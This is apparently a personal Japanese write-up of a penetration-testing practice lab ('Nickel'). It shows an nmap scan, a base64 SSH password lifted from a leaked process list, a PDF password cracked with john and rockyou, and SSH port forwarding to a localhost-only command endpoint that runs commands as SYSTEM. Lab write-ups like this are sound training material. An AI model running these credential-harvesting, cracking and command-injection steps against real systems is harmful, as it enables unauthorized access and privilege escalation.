# 振り返りポイント
- APIPAアドレス

# works

```bash
└─$  sudo nmap -Pn -n $R -sC -sV -p- --open -T4
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-07 15:15 JST
Nmap scan report for 192.168.220.99
Host is up (0.071s latency).
Not shown: 57844 closed tcp ports (reset), 7678 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           FileZilla ftpd 0.9.60 beta
| ftp-syst: 
|_  SYST: UNIX emulated by FileZilla
22/tcp    open  ssh           OpenSSH for_Windows_8.1 (protocol 2.0)
| ssh-hostkey: 
|   3072 86:84:fd:d5:43:27:05:cf:a7:f2:e9:e2:75:70:d5:f3 (RSA)
|   256 9c:93:cf:48:a9:4e:70:f4:60:de:e1:a9:c2:c0:b6:ff (ECDSA)
|_  256 00:4e:d7:3b:0f:9f:e3:74:4d:04:99:0b:b1:8b:de:a5 (ED25519)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-08-07T06:20:30+00:00; 0s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: NICKEL
|   NetBIOS_Domain_Name: NICKEL
|   NetBIOS_Computer_Name: NICKEL
|   DNS_Domain_Name: nickel
|   DNS_Computer_Name: nickel
|   Product_Version: 10.0.18362
|_  System_Time: 2026-08-07T06:19:22+00:00
| ssl-cert: Subject: commonName=nickel
| Not valid before: 2026-08-06T05:21:33
|_Not valid after:  2027-02-05T05:21:33
5040/tcp  open  unknown
33333/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Site doesn't have a title.
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-08-07T06:19:22
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 271.20 seconds
                                                                                                                                          
┌──(banister㉿Tinkpad)-[~/projects/oscp/pg-plactice/nickel]
└─$ 
```

以下の二つがhttpで反応有
firefox --new-tab http://192.168.220.99:8089
firefox --new-tab http://192.168.220.99:33333

`169.254.144.247:33333` という別のホストにGETしている。
`33333` は、$Rにも空いている。関係があるのか？

```bash
└─$ curl -i http://$R:8089                          
HTTP/1.1 200 OK
Content-Length: 474
Server: Microsoft-HTTPAPI/2.0
Date: Fri, 07 Aug 2026 00:34:40 GMT

<h1>DevOps Dashboard</h1>
<hr>
<form action='http://169.254.144.247:33333/list-current-deployments' method='GET'>
<input type='submit' value='List Current Deployments'>
</form>
<br>
<form action='http://169.254.144.247:33333/list-running-procs' method='GET'>
<input type='submit' value='List Running Processes'>
</form>
<br>
<form action='http://169.254.144.247:33333/list-active-nodes' method='GET'>
<input type='submit' value='List Active Nodes'>
</form>
<hr>                                                                                                                                      
```

TODO: ポイント、APIPAキーワード

データが必須。もしくは、Content-Lengthを使用できるというようなメッセージ。

```bash
└─$ curl -i -X POST http://192.168.220.99:33333/list-current-deployments
HTTP/1.1 411 Length Required
Content-Type: text/html; charset=us-ascii
Server: Microsoft-HTTPAPI/2.0
Date: Fri, 07 Aug 2026 01:36:38 GMT
Connection: close
Content-Length: 344

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN""http://www.w3.org/TR/html4/strict.dtd">
<HTML><HEAD><TITLE>Length Required</TITLE>
<META HTTP-EQUIV="Content-Type" Content="text/html; charset=us-ascii"></HEAD>
<BODY><h2>Length Required</h2>
<hr><p>HTTP Error 411. The request must be chunked or have a content length.</p>
</BODY></HTML>
```

エラーが出なくなった。が、有用な情報なし。

```bash
└─$ curl -i -X POST -H 'Content-Length: 0' http://192.168.220.99:33333/list-current-deployments
HTTP/1.1 200 OK
Content-Length: 22
Server: Microsoft-HTTPAPI/2.0
Date: Fri, 07 Aug 2026 01:37:34 GMT

<p>Not Implemented</p>                                                                                                                    
```

他のエンドポイントも確認。ssh発見。

```bash
└─$ curl -i -X POST -H 'Content-Length: 0' http://192.168.220.99:33333/list-running-procs      
HTTP/1.1 200 OK
Content-Length: 3082
Server: Microsoft-HTTPAPI/2.0
Date: Fri, 07 Aug 2026 01:37:59 GMT

(・・・抜粋・・・)

name        : powershell.exe
commandline : powershell.exe -nop -ep bypass C:\windows\system32\ws80.ps1

name        : cmd.exe
commandline : cmd.exe C:\windows\system32\DevTasks.exe --deploy C:\work\dev.yaml --user ariah -p 
              "Tm93aXNlU2xvb3BUaGVvcnkxMzkK" --server nickel-dev --protocol ssh

name        : dllhost.exe
commandline : C:\Windows\system32\dllhost.exe /Processid:{02D4B3F1-FD88-11D1-960D-00805FC79235}

name        : MicrosoftEdgeUpdate.exe
commandline : "C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /c

name        : taskhostw.exe
commandline : taskhostw.exe
```

このパスワードではログインできない。

```bash
└─$ echo Tm93aXNlU2xvb3BUaGVvcnkxMzkK
Tm93aXNlU2xvb3BUaGVvcnkxMzkK
```

Base64でデコードしてみるとそれっぽい

```bash                                                                                                                                      
└─$ echo Tm93aXNlU2xvb3BUaGVvcnkxMzkK | base64 -d
NowiseSloopTheory139
```

ユーザーフラグ発見

```bash
└─$ ssh ariah@$R                                 

Microsoft Windows [Version 10.0.18362.1016]
(c) 2019 Microsoft Corporation. All rights reserved.
```

```ps1
ariah@NICKEL C:\Users\ariah>
Try the new cross-platform PowerShell https://aka.ms/pscore6

PS C:\Users\ariah> ls Desktop
    Directory: C:\Users\ariah\Desktop
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         8/6/2026   5:17 PM             34 local.txt

PS C:\Users\ariah> cat Desktop/local.txt
6d4b4480008e72977dbcd4bbd167b0e1
```

ルートへの手がかりを探す。
ftpの中になんかあった。ので、scp用にホームにコピー。

```ps1
PS C:\Users\ariah> ls
PS C:\Users\ariah> cd ../..
PS C:\> ls ftp
    Directory: C:\ftp


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         9/1/2020  11:02 AM          46235 Infrastructure.pdf


PS C:\> cp .\ftp\Infrastructure.pdf .\Users\ariah\
```

```bash
└─$ scp ariah@$R:~/Infrastructure.pdf .
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
ariah@192.168.220.99's password: 
Infrastructure.pdf                                                                                      100%   45KB 151.0KB/s   00:00    
                                                                                                                                          
└─$ ls                               
hydra.restore  Infrastructure.pdf  pentest-memo.md  work.md
```

ダウロード成功。開くとパスワードを聞かれる。
以下、特に有用な情報なし。

```bash
└─$ exiftool Infrastructure.pdf 
ExifTool Version Number         : 13.50
File Name                       : Infrastructure.pdf
Directory                       : .
File Size                       : 46 kB
File Modification Date/Time     : 2026:08:07 14:25:39+09:00
File Access Date/Time           : 2026:08:07 11:41:00+09:00
File Inode Change Date/Time     : 2026:08:07 14:25:39+09:00
File Permissions                : -rw-------
File Type                       : PDF
File Type Extension             : pdf
MIME Type                       : application/pdf
PDF Version                     : 1.7
Linearized                      : No
Encryption                      : Standard V4.4 (128-bit)
User Access                     : Print, Modify, Copy, Fill forms, Extract, Print high-res
Warning                         : Document is password protected (use Password option)
```

```bash
└─$ pdf2john ./Infrastructure.pdf > a.hash
./Infrastructure.pdf:$pdf$4*4*128*-1060*1*16*14350d814f7c974db9234e3e719e360b*32*6aa1a24681b93038947f76796470dbb100000000000000000000000000000000*32*d9363dc61ac080ac4b9dad4f036888567a2d468a6703faf6216af1eb307921b0
```

a.hashから最初の部分を削除して以下の様にする。
```a.hash
$pdf$4*4*128*-1060*1*16*14350d814f7c974db9234e3e719e360b*32*6aa1a24681b93038947f76796470dbb100000000000000000000000000000000*32*d9363dc61ac080ac4b9dad4f036888567a2d468a6703faf6216af1eb307921b0
```

johnのフォーマットを調べる。JtR Format: pdfなので、pdfということがわかる。

```bash
└─$ hashid -j ./ a.hash                                                           
--File './a.hash'--
Analyzing '$pdf$4*4*128*-1060*1*16*14350d814f7c974db9234e3e719e360b*32*6aa1a24681b93038947f76796470dbb100000000000000000000000000000000*32
*d9363dc61ac080ac4b9dad4f036888567a2d468a6703faf6216af1eb307921b0'
[+] PDF 1.4 - 1.6 (Acrobat 5 - 8) [JtR Format: pdf]
--End of file './a.hash'--                                                                                                             
```

レインボー
パスワードは、 `ariah4168`

```bash
└─$ john --format=pdf --wordlist=/usr/share/wordlists/rockyou.txt --fork=14 a.hash
Using default input encoding: UTF-8
Loaded 1 password hash (PDF [MD5 SHA2 RC4/AES 32/64])
Cost 1 (revision) is 4 for all loaded hashes
Node numbers 1-14 of 14 (fork)
Press 'q' or Ctrl-C to abort, almost any other key for status
ariah4168        (?)     
9 0g 0:00:00:40 DONE (2026-08-07 14:37) 0g/s 25394p/s 25394c/s 25394C/s    0109381602..     123d
Session completed. 
```

PDFの中身は以下のような感じ
再度、winにsshしたが、http://nickel/以外は、`Could not resolve host name`

```bat
Infrastructure Notes
Temporary Command endpoint: http://nickel/?
Backup system: http://nickel-backup/backup
NAS: http://corp-nas/files
```

どれも、kaliのhostsには書いていないので、当然kaliからはアクセスできない。
再度、ターゲットに入って名前解決が出来ているか確認してみる。


```bat
ariah@NICKEL C:\Users\ariah>nslookup nickeli
Server:  UnKnown
Address:  192.168.224.254

*** UnKnown can't find nickeli: Non-existent domain

ariah@NICKEL C:\Users\ariah>nslookup nickel
Server:  UnKnown
Address:  192.168.224.254

*** UnKnown can't find nickel: Non-existent domain

ariah@NICKEL C:\Users\ariah>nslookup nickel-backup
Server:  UnKnown
Address:  192.168.224.254

*** UnKnown can't find nickel-backup: Non-existent domain

ariah@NICKEL C:\Users\ariah>nslookup corp-nas
Server:  UnKnown
Address:  192.168.224.254

*** UnKnown can't find corp-nas: Non-existent domain
```

全部だめだった。
さっきのURLはどれもポート番号が指定されていなく、80番である。
しかし、nmapでは80は空いていなかった。
ターゲットマシーンの中から、開放ポートを確認してみる。


```bat
ariah@NICKEL C:\Users\ariah>netstat -an

Active Connections

  Proto  Local Address          Foreign Address        State
  TCP    0.0.0.0:21             0.0.0.0:0              LISTENING
  TCP    0.0.0.0:22             0.0.0.0:0              LISTENING
・・・（省略）・・・
  TCP    127.0.0.1:80           0.0.0.0:0              LISTENING
  TCP    127.0.0.1:14147        0.0.0.0:0              LISTENING
```

外部には公開されていないが、中からは80が空いている。
curlも入っていた。
中からはアクセスできる。

```
ariah@NICKEL C:\Users\ariah>curl http://127.0.0.1/?
<!doctype html><html><body>dev-api started at 2025-12-07T05:47:35

        <pre></pre>
</body></html>
```

kaliで、ポートフォワーディングを設定。

```bash
└─$ ssh -N -f -L 8080:127.0.0.1:80 ariah@$R
ariah@192.168.224.99's password: 
                                                                                                                                          
└─$ ps -ef              
UID          PID    PPID  C STIME TTY          TIME CMD
・・・（省略）・・・
banister  146736   65717  0 10:59 ?        00:00:00 ssh -N -f -L 8080:127.0.0.1:80 ariah@192.168.224.99
                                                                                                                                          
└─$ ss -antu                               
Netid         State           Recv-Q          Send-Q                    Local Address:Port                      Peer Address:Port         
tcp           LISTEN          0               4096                          127.0.0.1:11434                          0.0.0.0:*            
・・・（省略）・・・
tcp           LISTEN          0               128                           127.0.0.1:8080                           0.0.0.0:*            
```

kaliから、F/Wの中のwebサーバーにcurlを試す。
PDFには、 `Temporary Command endpoint: ` と書いてあった。
コマンドが打てそう。

```bash
└─$ curl localhost:8080/?                                                                
<!doctype html><html><body>dev-api started at 2025-12-07T05:47:35

        <pre></pre>
</body></html>                                                                                                                            
```

```bash
└─$ curl localhost:8080/whoami
<!doctype html><html><body>Incorrect Parameter</body></html>                                                                              
                                                            
└─$ curl localhost:8080/?whoami
<!doctype html><html><body>dev-api started at 2025-12-07T05:47:35

        <pre>nt authority\system
</pre>
</body></html>                                                                                                                            
```

`nt authority\system` 成功。最高権限を持っている。

shellもpowershellだった。

```bash
└─$ curl http://localhost:8080/?cat%20../../Users/Administrator/Desktop/proof.txt
<!doctype html><html><body>dev-api started at 2025-12-07T05:47:35

        <pre>52ef539a8b8b3567bb5802af525b893a
</pre>
</body></html>                                                                                                                            
```

## Tag
APIPA,apipa,ポートフォワーディング,ssh,exiftool,pdf

